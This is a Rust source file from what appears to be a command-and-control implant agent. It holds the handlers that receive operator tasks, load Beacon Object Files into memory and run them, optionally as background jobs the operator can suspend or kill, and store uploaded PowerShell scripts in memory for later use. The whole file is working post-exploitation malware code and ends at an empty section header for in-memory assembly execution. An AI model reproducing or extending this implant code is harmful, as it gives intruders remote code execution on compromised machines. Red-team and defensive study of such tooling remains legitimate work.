//! BOF/assembly execution and job management handlers.

use red_cell_common::demon::DemonCommand;
use tracing::{info, warn};

use super::{
    DispatchResult, MemFileStore, PsScriptStore, Response, parse_bytes_le, parse_u32_le,
    write_bytes_le, write_u32_le,
};
use crate::coffeeldr::BofOutputQueue;
use crate::config::SpecterConfig;
use crate::job::JobStore;
use std::sync::{Arc, Mutex};

use red_cell_common::transport::kcp::KcpSession;

#[cfg(windows)]
use crate::job::JOB_TYPE_THREAD;

use crate::coffeeldr;

// ─── COMMAND_INLINE_EXECUTE (20) ────────────────────────────────────────────

/// Handle a `CommandInlineExecute` task: load and execute a BOF (COFF object file).
///
/// Incoming payload (LE): `[function_name: string][bof_file_id: u32][params_file_id: u32][flags: i32]`
///
/// `flags`:
///   - 0 → non-threaded execution
///   - 1 → threaded execution
///   - 2 → use agent config default (`coffee_threaded`)
///
/// The handler retrieves the BOF object and parameter data from the in-memory
/// file store, then delegates to the [`coffeeldr`] module for COFF loading and
/// execution.  Results are returned as one or more callbacks with the
/// `CommandInlineExecute` command ID.
pub(super) fn handle_inline_execute(
    payload: &[u8],
    request_id: u32,
    config: &SpecterConfig,
    mem_files: &mut MemFileStore,
    job_store: &mut JobStore,
    bof_output_queue: &BofOutputQueue,
    transport: Option<Arc<Mutex<KcpSession>>>,
) -> DispatchResult {
    // job_store, bof_output_queue, request_id 只在 Windows 的线程分支里用；
    // transport 在非 Windows 也没有屏幕通道，一并标记为已使用。
    #[cfg(not(windows))]
    let _ = (job_store, bof_output_queue, request_id, transport);

    let mut offset = 0;

    // Parse function name (length-prefixed UTF-8 string)
    let func_name_bytes = match parse_bytes_le(payload, &mut offset) {
        Ok(b) => b,
        Err(e) => {
            warn!("InlineExecute: failed to parse function name: {e}");
            return inline_execute_error(coffeeldr::BOF_COULD_NOT_RUN);
        }
    };
    let function_name =
        String::from_utf8_lossy(&func_name_bytes).trim_end_matches('\0').to_string();

    let bof_file_id = match parse_u32_le(payload, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!("InlineExecute: failed to parse bof_file_id: {e}");
            return inline_execute_error(coffeeldr::BOF_COULD_NOT_RUN);
        }
    };

    let params_file_id = match parse_u32_le(payload, &mut offset) {
        Ok(v) => v,
        Err(e) => {
            warn!("InlineExecute: failed to parse params_file_id: {e}");
            return inline_execute_error(coffeeldr::BOF_COULD_NOT_RUN);
        }
    };

    let flags = match parse_u32_le(payload, &mut offset) {
        Ok(v) => v as i32,
        Err(e) => {
            warn!("InlineExecute: failed to parse flags: {e}");
            return inline_execute_error(coffeeldr::BOF_COULD_NOT_RUN);
        }
    };

    // Retrieve BOF object data from MemFileStore.
    //
    // 用 remove 而不是 get：into_data 会消耗条目（磁盘后端还要删临时文件），
    // 取出即视为交付，与 PsImport / AssemblyInlineExecute 的处理保持一致。
    let bof_data = match mem_files.remove(&bof_file_id) {
        Some(mf) if mf.is_complete() => mf.into_data(),
        Some(_) => {
            warn!(bof_file_id, "InlineExecute: BOF memfile not complete");
            mem_files.remove(&params_file_id);
            return inline_execute_error(coffeeldr::BOF_COULD_NOT_RUN);
        }
        None => {
            warn!(bof_file_id, "InlineExecute: BOF memfile not found");
            return inline_execute_error(coffeeldr::BOF_COULD_NOT_RUN);
        }
    };

    // Retrieve argument data from MemFileStore (may be empty).
    //
    // 同样用 remove；为空的参数载荷是合法情况，取不到只意味着没有参数。
    let arg_data = match mem_files.remove(&params_file_id) {
        Some(mf) if mf.is_complete() => mf.into_data(),
        Some(_) => {
            warn!(params_file_id, "InlineExecute: params memfile not complete");
            return inline_execute_error(coffeeldr::BOF_COULD_NOT_RUN);
        }
        None => Vec::new(), // No params is valid
    };

    // Determine threading mode
    let threaded = match flags {
        0 => false,
        1 => true,
        _ => config.coffee_threaded, // use config default
    };

    info!(
        function = %function_name,
        bof_size = bof_data.len(),
        arg_size = arg_data.len(),
        threaded,
        "InlineExecute: executing BOF"
    );

    // Install spawn config into thread-local context so Beacon API callbacks
    // (BeaconGetSpawnTo, BeaconSpawnTemporaryProcess) can access it.
    let bof_ctx = coffeeldr::BofContext {
        spawn64: config.spawn64.as_ref().map(|s| {
            let mut v: Vec<u16> = s.encode_utf16().collect();
            if v.last() != Some(&0) {
                v.push(0);
            }
            v
        }),
        spawn32: config.spawn32.as_ref().map(|s| {
            let mut v: Vec<u16> = s.encode_utf16().collect();
            if v.last() != Some(&0) {
                v.push(0);
            }
            v
        }),
    };
    coffeeldr::set_bof_context(&bof_ctx);

    // On Windows, attempt to run the BOF in a background thread when requested.
    // If the thread spawns successfully, register it in the job store so the
    // operator can suspend/resume/kill it via CommandJob, then return without
    // waiting for the BOF to finish.  On failure (or on non-Windows), fall
    // through to synchronous execution.
    #[cfg(windows)]
    if threaded {
        // 停止标志由任务线程与 JobStore 共享，BOF 用 SlJobStopRequested 轮询。
        let stop_flag = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
        match coffeeldr::coffee_execute_threaded(
            function_name.clone(),
            bof_data.clone(),
            arg_data.clone(),
            bof_output_queue.clone(),
            request_id,
            bof_ctx.clone(),
            stop_flag.clone(),
            transport.clone(),
            config.memory_alloc,
        ) {
            Some(handle) => {
                let job_id = job_store.add(JOB_TYPE_THREAD, handle, request_id);
                job_store.set_stop_flag(job_id, stop_flag);
                info!(job_id, function = %function_name, "BOF thread started and registered");
                mem_files.remove(&bof_file_id);
                mem_files.remove(&params_file_id);
                coffeeldr::clear_bof_context();
                // No immediate response — callbacks will be queued in
                // bof_output_queue and drained by the main agent loop.
                return DispatchResult::Ignore;
            }
            None => {
                warn!("InlineExecute: CreateThread failed — falling back to sync execution");
            }
        }
    }

    // Execute the BOF synchronously (non-Windows, or when threaded spawn failed).
    // 同步分支同样要装 KCP 会话：BOF 里可能直接调 SlTransportSend/Recv。
    crate::bof_transport::install(transport);
    let result = coffeeldr::coffee_execute_with_profile(
        &function_name,
        &bof_data,
        &arg_data,
        threaded,
        config.memory_alloc,
    );
    crate::bof_transport::clear();
    coffeeldr::clear_bof_context();

    // Clean up memfiles
    mem_files.remove(&bof_file_id);
    mem_files.remove(&params_file_id);

    // Convert BOF callbacks to dispatch responses
    let responses: Vec<Response> = result
        .callbacks
        .into_iter()
        .map(|cb| {
            let mut out = Vec::new();
            write_u32_le(&mut out, cb.callback_type);
            out.extend_from_slice(&cb.payload);
            Response::new(DemonCommand::CommandInlineExecute, out)
        })
        .collect();

    if responses.len() == 1 {
        DispatchResult::Respond(responses.into_iter().next().unwrap_or_else(|| {
            let mut out = Vec::new();
            write_u32_le(&mut out, coffeeldr::BOF_COULD_NOT_RUN);
            Response::new(DemonCommand::CommandInlineExecute, out)
        }))
    } else {
        DispatchResult::MultiRespond(responses)
    }
}

/// Build an inline-execute error response with the given BOF callback type.
fn inline_execute_error(callback_type: u32) -> DispatchResult {
    let mut out = Vec::new();
    write_u32_le(&mut out, callback_type);
    DispatchResult::Respond(Response::new(DemonCommand::CommandInlineExecute, out))
}

// ─── COMMAND_PS_IMPORT (0x1011) ────────────────────────────────────────────

/// Handle a `CommandPsImport` task: store a PowerShell script in memory.
///
/// Incoming payload (LE): `[script_mem_file_id: u32]`
///
/// The script bytes are retrieved from the in-memory file store (uploaded via
/// `CommandMemFile`).  If no memfile ID is present in the payload, the raw
/// payload bytes are used directly (backwards-compatible path).
///
/// Response callback: `[output: string]` — empty string on success, error
/// message on failure.
pub(super) fn handle_ps_import(
    payload: &[u8],
    ps_scripts: &mut PsScriptStore,
    mem_files: &mut MemFileStore,
) -> DispatchResult {
    let mut offset = 0;

    // Try to parse a memfile ID first; fall back to raw bytes
    let script_data = if let Ok(mem_file_id) = parse_u32_le(payload, &mut offset) {
        match mem_files.remove(&mem_file_id) {
            Some(mf) if mf.is_complete() => mf.into_data(),
            Some(_) => {
                warn!(mem_file_id, "PsImport: memfile not complete");
                return ps_import_response("PowerShell import failed: incomplete transfer");
            }
            None => {
                // No memfile with this ID — treat remaining payload as script bytes
                if payload.len() > 4 {
                    payload[4..].to_vec()
                } else {
                    return ps_import_response("PowerShell import failed: no script data");
                }
            }
        }
    } else {
        // No u32 parseable — use entire payload as script data
        payload.to_vec()
    };

    if script_data.is_empty() {
        return ps_import_response("PowerShell import failed: empty script");
    }

    info!(size = script_data.len(), "PsImport: script stored");
    *ps_scripts = script_data;

    // Empty string = success
    ps_import_response("")
}

/// Build a `CommandPsImport` callback response.
///
/// Payload (LE): `[output: bytes (UTF-8 string)]` — empty string means success.
fn ps_import_response(message: &str) -> DispatchResult {
    let mut out = Vec::new();
    write_bytes_le(&mut out, message.as_bytes());
    DispatchResult::Respond(Response::new(DemonCommand::CommandPsImport, out))
}

// ─── COMMAND_ASSEMBLY_INLINE_EXECUTE (0x2001) ──────────────────────────────
